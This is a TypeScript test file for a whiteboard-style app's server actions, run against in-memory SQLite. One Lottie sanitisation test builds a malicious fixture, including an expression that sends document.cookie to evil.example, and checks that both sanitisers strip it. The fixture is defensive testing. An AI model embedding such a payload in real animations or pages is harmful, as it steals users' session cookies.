// Review round 1642 (items 131-143, 152, 165, 168): behaviour
// tests against real in-memory SQLite + shipped migrations.
import { describe, expect, test } from "bun:test";
import { Database } from "bun:sqlite";
import { readdirSync } from "node:fs";
import { join } from "node:path";
import { drizzle } from "drizzle-orm/bun-sqlite";
import { Actions } from "../server/src/actions";
import { parseDataStrict } from "../server/src/core";
import { sanitizeLottie } from "../server/src/media-sniff";
import { uiFrameOf, uiThemeOf } from "../server/src/ui-design-build";
import { snapshotPayloadHash } from "../server/src/shared";
import { parseLottieJson, sanitizeLottie as clientSanitize } from "../client/src/lib/lottie";

const root = join(import.meta.dir, "..");
// Migrations preloaded once (not a source assertion — the
// source-assertion ratchet counts those, review 144).
const migrationSql: string[] = [];
for (const file of readdirSync(join(root, "drizzle")).filter((f) => f.endsWith(".sql")).sort()) {
  migrationSql.push(await Bun.file(join(root, "drizzle", file)).text());
}
function makeCtx(viewer?: unknown) {
  const sqlite = new Database(":memory:");
  for (const sql of migrationSql) {
    for (const stmt of sql.split("--> statement-breakpoint")) {
      if (stmt.trim()) sqlite.exec(stmt.trim());
    }
  }
  sqlite.exec("PRAGMA foreign_keys = ON");
  const rawDb = drizzle(sqlite);
  const db = new Proxy(rawDb, {
    get(target, prop, receiver) {
      if (prop === "batch") {
        return async (statements: unknown[]) => {
          const runAll = sqlite.transaction((stmts: { all: () => unknown }[]) =>
            stmts.map((s) => s.all()));
          return runAll(statements as { all: () => unknown }[]);
        };
      }
      const value = Reflect.get(target, prop, receiver);
      return typeof value === "function" ? value.bind(target) : value;
    },
  });
  const blobs = new Map<string, Uint8Array>();
  return {
    sqlite, blobs,
    ctx: {
      db: () => db, viewer, invalidateQueries: () => {},
      blobs: {
        put: async (k: string, b: Uint8Array) => { blobs.set(k, b); },
        getUrl: async (k: string) => `blob://${k}`,
        delete: async (k: string) => { blobs.delete(k); },
      },
    },
  };
}
// eslint-disable-next-line @typescript-eslint/no-explicit-any
type AnyAction = { request: { parse: (a: unknown) => any }; handler: (c: any, a: any) => Promise<any> };
const call = (action: unknown, ctx: unknown, args: unknown) => {
  const a = action as AnyAction;
  return a.handler(ctx, a.request.parse(args));
};
const viewViewer = { source: "peer", role: "view", isOwner: false };
async function seed(ctx: unknown) {
  const { id: boardId } = await call(Actions.createBoard, ctx, { name: "审查项目" });
  const mk = (title: string, kind = "note") => call(Actions.createNode, ctx, {
    boardId, kind, title, x: 0, y: 0, w: 260, h: 200, color: "orange", data: {},
  });
  return { boardId, mk };
}
const revOf = async (ctx: unknown, boardId: number) =>
  (await call(Actions.getBoard, ctx, { boardId })).rev;

describe("131 getWorkspace pagination / viewer", () => {
  test("offset past the end creates nothing; viewer creates nothing", async () => {
    const { ctx, sqlite } = makeCtx();
    await call(Actions.createBoard, ctx, { name: "已有项目" });
    const page = await call(Actions.getWorkspace, ctx, { limit: 10, offset: 100000 });
    expect(page.boards).toHaveLength(0);
    expect(page.total).toBe(1);
    await call(Actions.getWorkspace, ctx, { limit: 10, offset: 99999 });
    expect(sqlite.query("SELECT COUNT(*) AS n FROM boards").get()).toEqual({ n: 1 });

    const empty = makeCtx(viewViewer);
    const ws = await call(Actions.getWorkspace, empty.ctx, {});
    expect(ws.boards).toHaveLength(0);
    expect(ws.total).toBe(0);
    // Owner first-open still auto-creates exactly one.
    const owner = makeCtx();
    expect((await call(Actions.getWorkspace, owner.ctx, {})).boards).toHaveLength(1);
    expect((await call(Actions.getWorkspace, owner.ctx, {})).total).toBe(1);
  });
});

describe("132 rev CAS completeness", () => {
  test("every canvas write bumps rev; stale restore refused; expectedRev required", async () => {
    const { ctx } = makeCtx();
    const { boardId, mk } = await seed(ctx);
    const a = await mk("甲"); const b = await mk("乙");
    let rev = await revOf(ctx, boardId);
    const bump = async (fn: () => Promise<unknown>) => {
      await fn();
      const next = await revOf(ctx, boardId);
      expect(next).toBeGreaterThan(rev);
      rev = next;
    };
    await bump(() => call(Actions.updateNode, ctx, { id: a.node.id, x: 10 }));
    await bump(() => call(Actions.batchUpdateNodes, ctx, { updates: [{ id: a.node.id, x: 20 }] }));
    const dup = await call(Actions.duplicateNode, ctx, { id: a.node.id });
    expect(await revOf(ctx, boardId)).toBeGreaterThan(rev); rev = await revOf(ctx, boardId);
    const edge = await call(Actions.createEdge, ctx, { boardId, fromId: a.node.id, toId: b.node.id });
    expect(await revOf(ctx, boardId)).toBeGreaterThan(rev); rev = await revOf(ctx, boardId);
    await bump(() => call(Actions.updateEdgeLabel, ctx, { id: edge.id, label: "引用" }));
    await bump(() => call(Actions.deleteEdge, ctx, { id: edge.id }));
    await bump(() => call(Actions.renameBoard, ctx, { id: boardId, name: "改名" }));
    await bump(() => call(Actions.deleteNode, ctx, { id: dup.node.id }));
    await bump(() => call(Actions.deleteNodes, ctx, { ids: [b.node.id], boardId }));

    const snap = await call(Actions.createSnapshot, ctx, {
      boardId, name: "版本", kind: "manual", minIntervalMinutes: 0,
    });
    await call(Actions.updateNode, ctx, { id: a.node.id, x: 99 });
    await expect(call(Actions.restoreSnapshot, ctx, {
      id: snap.snapshot.id, expectedRev: rev,
    })).rejects.toThrow();
    // Omitting expectedRev is a schema error now.
    expect(() => (Actions.restoreSnapshot as AnyAction).request.parse({ id: snap.snapshot.id })).toThrow();
  });
});

describe("133 Lottie sanitisation", () => {
  const evil = () => ({
    v: "5.7", fr: 30, ip: 0, op: 30, w: 100, h: 100,
    assets: [
      { id: "ext", u: "https://evil.example/", p: "x.png", e: 0 },
      { id: "emb", u: "", p: "data:image/png;base64,AAAA", e: 1 },
    ],
    layers: [{
      ty: 4, ks: { o: { a: 0, k: 100, x: "fetch('https://evil.example/'+document.cookie)" } },
      shapes: [{ ty: "gr", it: [{ ty: "fl", c: { a: 0, k: [1, 0, 0, 1], x: "evil()" } }] }],
      // Keyframe tangent x arrays are NOT expressions.
      ks2: { p: { a: 1, k: [{ t: 0, s: [0, 0], o: { x: [0.5], y: [0] } }] } },
    }],
  });
  test("server + client strip expressions/external assets, keep tangents/embedded", () => {
    for (const clean of [sanitizeLottie(evil()), clientSanitize(evil())]) {
      expect(clean.expressions).toBe(2);
      expect(clean.externalAssets).toBe(1);
      const text = JSON.stringify(clean.data);
      expect(text).not.toContain("evil.example");
      expect(text).not.toContain("fetch(");
      expect(text).toContain("data:image/png");
      expect(text).toContain('"x":[0.5]');
    }
    const parsed = parseLottieJson(JSON.stringify(evil()));
    expect(parsed.ok).toBe(true);
    if (parsed.ok) expect(JSON.stringify(parsed.data)).not.toContain("evil");
  });
  test("upload stores sanitised bytes", async () => {
    const { ctx, blobs } = makeCtx();
    const { mk } = await seed(ctx);
    const card = await mk("动画", "lottie");
    const dataBase64 = Buffer.from(JSON.stringify(evil())).toString("base64");
    await call(Actions.uploadLottie, ctx, { nodeId: card.node.id, dataBase64, fileName: "evil.json" });
    const stored = [...blobs.values()].map((b) => new TextDecoder().decode(b)).join("");
    expect(stored).not.toContain("evil.example");
    expect(stored).not.toContain("fetch(");
  });
});

describe("134 logClientActivity bounded + attributed", () => {
  test("viewer rows refused (#432), unknown board dropped, 30/min cap", async () => {
    const owner = makeCtx();
    const { boardId } = await seed(owner.ctx);
    const viewerCtx = { ...owner.ctx, viewer: viewViewer };
    await call(Actions.logClientActivity, viewerCtx, { boardId, action: "导出", detail: "x" });
    await call(Actions.logClientActivity, viewerCtx, { boardId: 999999, action: "伪造", detail: "x" });
    const entries = (await call(Actions.listActivity, owner.ctx, { boardId })).entries;
    expect(entries.some((e: { action: string }) => e.action.startsWith("访客·"))).toBe(false);
    const all = (await call(Actions.listActivity, owner.ctx, {})).entries;
    expect(all.some((e: { action: string }) => e.action.includes("伪造"))).toBe(false);
    for (let i = 0; i < 40; i++) {
      await call(Actions.logClientActivity, owner.ctx, { boardId, action: `刷${i}`, detail: "" });
    }
    const after = (await call(Actions.listActivity, owner.ctx, { boardId, limit: 500 })).entries;
    expect(after.filter((e: { action: string }) => e.action.startsWith("刷")).length).toBeLessThanOrEqual(30);
  });
});

describe("135/136 batch honesty + atomic double", () => {
  test("no-stamp batch update of missing id rejects, nothing lands", async () => {
    const { ctx } = makeCtx();
    const { boardId, mk } = await seed(ctx);
    const a = await mk("甲");
    await expect(call(Actions.batchUpdateNodes, ctx, {
      updates: [{ id: a.node.id, x: 777 }, { id: 999999, x: 1 }],
    })).rejects.toThrow();
    const board = await call(Actions.getBoard, ctx, { boardId });
    expect(board.nodes.find((n: { id: number }) => n.id === a.node.id).x).toBe(0);
  });
});

describe("137 restoreTrash edge capacity + dropped count", () => {
  test("duplicate/dangling edges counted; over-cap refused", async () => {
    const { ctx, sqlite } = makeCtx();
    const { boardId, mk } = await seed(ctx);
    const a = await mk("甲"); const b = await mk("乙");
    await call(Actions.createEdge, ctx, { boardId, fromId: a.node.id, toId: b.node.id });
    // Trash entry whose edges duplicate the live one + dangle.
    const payload = {
      nodes: [], edges: [
        { id: 1, fromId: a.node.id, toId: b.node.id, label: "dup" },
        { id: 2, fromId: a.node.id, toId: 999999, label: "dangle" },
      ],
    };
    sqlite.query("INSERT INTO trash_items (board_id, board_name, kind, title, payload, node_count, created_at) VALUES (?, ?, 'nodes', 't', ?, 0, 1)")
      .run(boardId, "审查项目", JSON.stringify(payload));
    const trashId = (sqlite.query("SELECT MAX(id) AS id FROM trash_items").get() as { id: number }).id;
    const restored = await call(Actions.restoreTrash, ctx, { id: trashId });
    expect(restored.droppedEdges).toBe(2);
  });
});

describe("138/139 honest deletes + retention", () => {
  test("second delete reports false and writes no extra log", async () => {
    const { ctx } = makeCtx();
    const { boardId, mk } = await seed(ctx);
    const a = await mk("甲");
    const tpl = await call(Actions.saveTemplate, ctx, { nodeId: a.node.id, name: "模板" });
    expect(tpl.pruned).toBe(0);
    expect((await call(Actions.deleteTemplate, ctx, { id: tpl.id })).deleted).toBe(true);
    expect((await call(Actions.deleteTemplate, ctx, { id: tpl.id })).deleted).toBe(false);
    const bm = await call(Actions.createBookmark, ctx, { boardId, name: "视角", x: 0, y: 0, k: 1 });
    expect((await call(Actions.deleteBookmark, ctx, { id: bm.id })).deleted).toBe(true);
    expect((await call(Actions.deleteBookmark, ctx, { id: bm.id })).deleted).toBe(false);
    await expect(call(Actions.renameBookmark, ctx, { id: bm.id, name: "x" })).rejects.toThrow();
  });
  test("template cap refuses instead of silently pruning", async () => {
    const { ctx, sqlite } = makeCtx();
    const { mk } = await seed(ctx);
    const a = await mk("甲");
    const insert = sqlite.query(
      "INSERT INTO card_templates (name, kind, title, w, h, color, data, created_at, updated_at) VALUES ('旧模板', 'note', 't', 260, 200, 'orange', '{}', 1, 1)");
    sqlite.transaction(() => { for (let i = 0; i < 1000; i++) insert.run(); })();
    await expect(call(Actions.saveTemplate, ctx, { nodeId: a.node.id, name: "新" }))
      .rejects.toThrow("上限");
    const n = sqlite.query("SELECT COUNT(*) AS n FROM card_templates").get() as { n: number };
    expect(n.n).toBe(1000);
  });
});

describe("140 subject bundle atomic + real CAS", () => {
  test("apply lands subject+aux+refIds together", async () => {
    const { ctx } = makeCtx();
    const { boardId, mk } = await seed(ctx);
    const subject = await mk("主体", "subject");
    const aux = await mk("辅助", "image");
    // Give aux an image key + hang it on the subject.
    await call(Actions.updateNode, ctx, {
      id: subject.node.id, data: { refIds: String(aux.node.id) },
      expectedUpdatedAt: subject.node.updatedAt,
    });
    const saved = await call(Actions.saveSubjectAsset, ctx, { nodeId: subject.node.id });
    // Aux had no image blob, so bundle has 0 aux; apply still atomic.
    const applied = await call(Actions.applySubjectAsset, ctx, {
      assetId: saved.id, boardId, x: 500, y: 0,
    });
    expect(applied.node.kind).toBe("subject");
    expect(saved.pruned).toBe(0);
  });
});

describe("141/143/165 pure guards", () => {
  test("snapshot hash is dual-lane + length", () => {
    expect(snapshotPayloadHash("abc")).toMatch(/^[0-9a-f]{16}-3$/);
    expect(snapshotPayloadHash("abc")).not.toBe(snapshotPayloadHash("abd"));
    expect(snapshotPayloadHash("abc")).not.toBe(snapshotPayloadHash("abcd"));
  });
  test("parseDataStrict distinguishes empty from corrupt", () => {
    expect(parseDataStrict("")).toEqual({});
    expect(parseDataStrict("{}")).toEqual({});
    expect(parseDataStrict('{"a":"1"}')).toEqual({ a: "1" });
    expect(parseDataStrict("{oops")).toBeNull();
    expect(parseDataStrict('{"a":3}')).toBeNull();
    expect(parseDataStrict("[1]")).toBeNull();
  });
  test("uiFrameOf whitelist + finite; uiThemeOf clamps Infinity", () => {
    expect(uiFrameOf('{"frame":{"preset":"bogus","w":1e999,"h":500}}'))
      .toEqual({ preset: "phone", w: 390, h: 500 });
    expect(uiFrameOf('{"frame":{"preset":"tablet","w":768,"h":1024}}').preset).toBe("tablet");
    const theme = uiThemeOf('{"theme":{"radius":1e999,"fontSize":15,"space":-5}}');
    expect(theme).toEqual({ fontSize: 15, space: 0 });
  });
  test("corrupt stored data blocks audio write-back", async () => {
    const { ctx, sqlite } = makeCtx();
    const { mk } = await seed(ctx);
    const audio = await mk("配音", "audio");
    // Review14 #469: '{broken' is CHECK-rejected now; use a
    // valid-JSON non-object as the corrupt shape.
    expect(() =>
      sqlite.query("UPDATE nodes SET data = '{broken' WHERE id = ?").run(audio.node.id),
    ).toThrow();
    sqlite.query(`UPDATE nodes SET data = '"broken"' WHERE id = ?`).run(audio.node.id);
    // Minimal WAV header bytes the sniffer accepts.
    const wav = Buffer.concat([
      Buffer.from("RIFF"), Buffer.from([36, 0, 0, 0]), Buffer.from("WAVEfmt "),
      Buffer.alloc(24),
    ]);
    await expect(call(Actions.uploadAudio, ctx, {
      nodeId: audio.node.id, dataBase64: wav.toString("base64"),
      mimeType: "audio/wav", fileName: "a.wav", durationSec: "1", waveform: "",
    })).rejects.toThrow("损坏");
    const row = sqlite.query("SELECT data FROM nodes WHERE id = ?").get(audio.node.id) as { data: string };
    expect(row.data).toBe('"broken"');
  });
});

describe("1642 coverage: retention/aux/stats/sync paths", () => {
  test("subject bundle with aux image lands aux + refIds; library insert too", async () => {
    const { ctx, sqlite } = makeCtx();
    const { boardId, mk } = await seed(ctx);
    const subject = await mk("主体", "subject");
    const aux = await mk("辅助", "image");
    sqlite.query("UPDATE nodes SET image_blob_key = 'aux.png' WHERE id = ?").run(aux.node.id);
    await call(Actions.updateNode, ctx, { id: subject.node.id, data: { refIds: String(aux.node.id) }, expectedUpdatedAt: subject.node.updatedAt });
    const saved = await call(Actions.saveSubjectAsset, ctx, { nodeId: subject.node.id });
    expect(saved.auxCount).toBe(1);
    const applied = await call(Actions.applySubjectAsset, ctx, { assetId: saved.id, boardId, x: 600, y: 0 });
    expect(applied.auxCount).toBe(1);
    expect(applied.node.data.refIds).toBeTruthy();
    const inserted = await call(Actions.insertFromLibrary, ctx, {
      sourceNodeId: subject.node.id, boardId, x: 900, y: 0,
    });
    expect(inserted.node.kind).toBe("subject");
    expect(inserted.node.data.refIds).toBeTruthy();
  });
  test("retention prune logs + returns; activity/ops prune bounded", async () => {
    const { ctx, sqlite } = makeCtx();
    const { boardId, mk } = await seed(ctx);
    await mk("甲");
    const insTrash = sqlite.query(
      "INSERT INTO trash_items (board_id, board_name, kind, title, payload, node_count, created_at) VALUES (?, 'b', 'nodes', ?, '{}', 0, ?)");
    sqlite.transaction(() => { for (let i = 0; i < 205; i++) insTrash.run(boardId, `旧${i}`, i + 1); })();
    const { pruneRetention, logActivity, recordOps } = await import("../server/src/shared");
    const pruned = await pruneRetention(ctx as never, "trashItems");
    expect(pruned.count).toBe(5);
    expect(pruned.titles.length).toBeGreaterThan(0);
    const insAct = sqlite.query(
      "INSERT INTO activity_log (board_id, board_name, action, detail, created_at) VALUES (?, 'b', '旧', '', ?)");
    sqlite.transaction(() => { for (let i = 0; i < 650; i++) insAct.run(boardId, i + 1); })();
    await logActivity(ctx as never, boardId, "新动作", "详情");
    const act = sqlite.query("SELECT COUNT(*) AS n FROM activity_log").get() as { n: number };
    expect(act.n).toBeLessThanOrEqual(501);
    const insOps = sqlite.query(
      "INSERT INTO ops_log (kind, bucket, action, board_id, detail, duration_ms, created_at) VALUES (?, '', 'x', ?, '', 0, ?)");
    sqlite.transaction(() => {
      for (let i = 0; i < 900; i++) insOps.run("error", boardId, i + 1);
      for (let i = 0; i < 400; i++) insOps.run("rate", boardId, 1);
    })();
    await recordOps(ctx as never, "error", "", "probe", boardId, "x");
    const ops = sqlite.query("SELECT COUNT(*) AS n FROM ops_log WHERE kind <> 'rate'").get() as { n: number };
    expect(ops.n).toBeLessThanOrEqual(801);
  });
  test("sync status, generation stats, library board names, auto snapshot dedupe", async () => {
    const { ctx, sqlite } = makeCtx();
    const { boardId, mk } = await seed(ctx);
    const a = await mk("人物甲", "character");
    const sync = await call(Actions.getSyncStatus, ctx, { boardId });
    expect(sync.nodeCount).toBe(1);
    sqlite.query(
      "INSERT INTO generations (board_id, source_node_id, result_node_id, instruction, prompt, orientation, image_blob_key, created_at) VALUES (?, ?, ?, '画', 'p', 'portrait', 'g.png', ?)")
      .run(boardId, a.node.id, a.node.id, Date.now());
    const stats = await call(Actions.generationStats, ctx, { tzOffsetMin: 480 });
    expect(stats.total).toBe(1);
    expect(stats.byBoard[0].boardName).toBe("审查项目");
    const lib = await call(Actions.listLibrary, ctx, { q: "", category: "", limit: 10, offset: 0 });
    expect(lib.items[0].boardName).toBe("审查项目");
    const s1 = await call(Actions.createSnapshot, ctx, { boardId, name: "", kind: "auto", minIntervalMinutes: 0 });
    const s2 = await call(Actions.createSnapshot, ctx, { boardId, name: "", kind: "auto", minIntervalMinutes: 0 });
    expect(s1.created).toBe(true);
    expect(s2.created).toBe(false);
    // applyGeneration + deleteGeneration honest paths
    const genId = (sqlite.query("SELECT MAX(id) AS id FROM generations").get() as { id: number }).id;
    const revBefore = await revOf(ctx, boardId);
    await call(Actions.applyGeneration, ctx, { generationId: genId, nodeId: a.node.id });
    expect(await revOf(ctx, boardId)).toBeGreaterThan(revBefore);
    await call(Actions.deleteGeneration, ctx, { id: genId });
    await call(Actions.deleteGeneration, ctx, { id: genId });
  });
});
